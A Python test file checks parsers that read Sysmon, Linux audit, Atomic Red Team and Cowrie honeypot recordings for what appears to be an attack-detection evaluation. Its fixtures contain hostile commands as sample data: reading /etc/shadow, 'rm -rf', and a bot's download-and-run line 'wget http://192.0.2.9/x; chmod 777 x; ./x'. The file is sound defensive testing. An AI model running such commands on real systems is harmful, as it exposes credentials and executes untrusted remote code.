"""Reading other people's recordings: a mistake here would look like a missed attack."""

import json
import runpy
from pathlib import Path

import pytest

splunk = runpy.run_path(
    str(Path(__file__).parents[1] / "evals" / "external" / "splunk.py")
)

SYSMON = (
    "<Event><System><EventID>1</EventID></System><EventData>"
    '<Data Name="UtcTime">2022-08-11 15:47:09.460</Data>'
    '<Data Name="ProcessId">12</Data><Data Name="ParentProcessId">11</Data>'
    '<Data Name="Image">/bin/sh</Data>'
    '<Data Name="CommandLine">sh -c cat /etc/shadow &gt; /tmp/x</Data>'
    '<Data Name="User">root</Data><Data Name="TerminalSessionId">4294967295</Data>'
    "</EventData></Event>"
)


def test_sysmon():
    other = SYSMON.replace("<EventID>1<", "<EventID>5<")
    (event,) = splunk["from_sysmon"](SYSMON + other)
    assert event["args"] == ["sh", "-c", "cat /etc/shadow > /tmp/x"]
    assert (event["pid"], event["ppid"], event["uid"]) == (12, 11, 0)
    assert event["exe"] == "/bin/sh" and event["ses"] is None


def test_audit_records_in_both_spellings():
    events = splunk["from_audit"](
        'type=EXECVE msg=audit(1723208811.169:1): argc=2 a0="chmod" a1="a b"\n'
        "type=EXECVE msg=audit(06/05/2025 09:37:16.123:2) : argc=2 a0=systemctl a1=x \n"
        "type=PROCTITLE msg=audit(06/05/2025 09:37:16.123:2) : proctitle=systemctl x \n"
        "type=PROCTITLE msg=audit(06/05/2025 09:37:16.123:3) : proctitle=rm -rf y \n"
        "type=SERVICE_STOP msg=audit(06/05/2025 09:37:16.123:4) : pid=1 \n"
    )
    assert [e["args"] for e in events] == [
        ["chmod", "a b"],
        ["systemctl", "x"],
        ["rm", "-rf", "y"],
    ]
    assert events[0]["comm"] == "chmod"


def test_sysmon_events_that_name_their_schema():
    named = SYSMON.replace("<Event>", '<Event xmlns="http://schemas.example/event">')
    assert splunk["is_sysmon"](named)
    assert len(splunk["from_sysmon"](named)) == 1


def test_a_script_is_read_as_the_programs_it_starts():
    pytest.importorskip("yaml")
    path = Path(__file__).parents[1] / "evals" / "external" / "atomic.py"
    atomic = runpy.run_path(str(path))
    script = """
    # a comment
    x=$(id -u); echo hi > /tmp/a && A=1 tar -cf \\
      /tmp/b /etc 2>/dev/null | wc -l
    if [ -f /x ]; then rm '/a b'; fi
    """
    assert atomic["programs"](script) == [
        ["id", "-u"],
        ["tar", "-cf", "/tmp/b", "/etc"],
        ["wc", "-l"],
        ["rm", "/a b"],
    ]
    assert atomic["with_children"](["sudo", "-u", "bob", "ls"])[1] == ["ls"]
    assert atomic["with_children"](["nohup", "./x", "1"])[1] == ["./x", "1"]


def test_what_a_bot_typed_is_replayed_as_one_login(tmp_path, monkeypatch):
    pytest.importorskip("yaml")
    folder = Path(__file__).parents[1] / "evals" / "external"
    monkeypatch.syspath_prepend(str(folder))
    cowrie = runpy.run_path(str(folder / "cowrie.py"))
    typed = ["cd /tmp || cd /; id", "wget http://192.0.2.9/x; chmod 777 x; ./x"]
    lines = [
        json.dumps(
            {
                "eventid": "cowrie.command.input",
                "session": session,
                "src_ip": address,
                "timestamp": f"2026-12-27T08:00:0{i}.000000Z",
                "input": text,
            }
        )
        for session, address in (
            ("a", "192.0.2.1"),
            ("b", "192.0.2.1"),
            ("our own test", "172.18.0.1"),
        )
        for i, text in enumerate(typed)
    ]
    (tmp_path / "cowrie.json").write_text("\n".join([*lines, '{"cut']))
    sessions, seen = cowrie["logins"](tmp_path)
    assert len(sessions) == 2 and seen["addresses"] == 1
    started = cowrie["events"](sessions[0])
    assert [e["comm"] for e in started] == ["id", "wget", "chmod", "x"]
    assert started[-1]["exe"] == "/tmp/x" and started[-1]["ppid"] == started[0]["ppid"]
    assert cowrie["judge"](sessions[0])["chains"]


def test_what_a_shell_was_given_is_run_too(monkeypatch):
    pytest.importorskip("yaml")
    folder = Path(__file__).parents[1] / "evals" / "external"
    monkeypatch.syspath_prepend(str(folder))
    cowrie = runpy.run_path(str(folder / "cowrie.py"))
    when = "2026-12-30T08:00:00.000000Z"
    typed = [(when, "busybox sh -c 'cd /tmp; sh x.sh'"), (when, "./y")]
    shell, inner, after = cowrie["events"](typed)
    assert inner["ppid"] == shell["pid"] and inner["cwd"] == "/tmp"
    assert after["exe"] == "/root/y" and after["ppid"] == shell["ppid"]
